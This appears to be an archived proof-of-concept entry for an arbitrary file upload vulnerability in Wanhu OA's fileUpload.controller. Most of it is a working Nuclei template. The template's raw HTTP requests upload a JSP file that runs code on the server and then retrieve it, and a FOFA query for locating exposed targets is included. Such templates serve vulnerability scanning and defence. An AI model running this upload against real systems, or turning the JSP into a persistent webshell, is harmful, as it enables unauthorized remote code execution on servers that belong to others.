---
title: 'wanhu-oa-fileupload-controller: Wanhu OA Fileupload Controller - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: Wanhu OA File Upload Controller
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-oa-fileupload-controller-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/6jL7gIv8rZdXxPJSX6DDCFNuHl_FO-8-FN5B4Qmw8DHhaZsybzZdeXQx1QbLHYWbv_LP_C1kf_a5QtbdFyMDwnJqgwux_kEvodiT0JtR_qjouOgvxYPD
references:
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload-scanner
- https://github.com/NET-Flowers/Wanhu-uploadfilecheck
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_228.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://mygit.osfipin.com/release/121573780
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_267.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
---

# wanhu-oa-fileupload-controller: Wanhu OA Fileupload Controller - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6jL7gIv8rZdXxPJSX6DDCFNuHl_FO-8-FN5B4Qmw8DHhaZsybzZdeXQx1QbLHYWbv_LP_C1kf_a5QtbdFyMDwnJqgwux_kEvodiT0JtR_qjouOgvxYPD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wanhu OA File Upload Controller
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file upload vulnerability in Wanhu OA fileUpload.controller. An attacker can upload any file through the vulnerability.

## PoC

```yaml
id: wanhu-oa-fileupload-controller

info:
  name: Wanhu OA Fileupload Controller - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    There is an arbitrary file upload vulnerability in Wanhu OA fileUpload.controller. An attacker can upload any file through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20fileUpload.controller%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md?plain=1#L24
    - https://github.com/tr0uble-mAker/POC-bomber/blob/d2433ac41eaa58eb4fb0876ec05e3b645e10ecd7/pocs/redteam/wanhu_oa_fileupload-controller_fileupload_2022.py#L20
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="万户网络-ezOFFICE"
  tags: wanhu,oa,fileupload,controller,intrusive,vuln
variables:
  num1: "{{rand_int(1000, 9999)}}"
  num2: "{{rand_int(1000, 9999)}}"
  result: "{{to_number(num1)*to_number(num2)}}"

http:
  - raw:
      - |
        POST /defaultroot/upload/fileUpload.controller HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=b0d829daa06c13d6b3e16b0ad21d1eed
        Cookie: OASESSIONID=416B4CE965CD27DEED8197A8528A33E6

        --b0d829daa06c13d6b3e16b0ad21d1eed
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.jsp"
        Content-Type: application/octet-stream

        <%out.print({{num1}}*{{num2}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
        --b0d829daa06c13d6b3e16b0ad21d1eed--
      - |
        GET /defaultroot/upload/html/{{filename}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && contains(body_1, "\"result\":\"success\"") && contains(body_1,"fileSize")'
          - 'status_code_2 == 200 && contains(body_2,"{{result}}")'
        condition: and

    extractors:
      - type: regex
        name: filename
        group: 1
        regex:
          - '"data":"(.*?)"'
        internal: true
# digest: 490a0046304402204af24cc33ac32e63fbd2c02fe04663a1576d1d3390b564b677823af36d7c2272022014f01b49a7df1129169c2aa66c40ad97d0086fcdee1446152d376698438fec51:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhu-oa-fileupload-controller-wanhu-oa-fileupload-controller-arbitrary-file-upload.yaml`](../../pocs/2025/2025_wanhu-oa-fileupload-controller-wanhu-oa-fileupload-controller-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-oa-fileupload-controller-arbitrary-file-upload.yaml
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload-scanner
- https://github.com/NET-Flowers/Wanhu-uploadfilecheck
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_228.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://mygit.osfipin.com/release/121573780
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_267.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
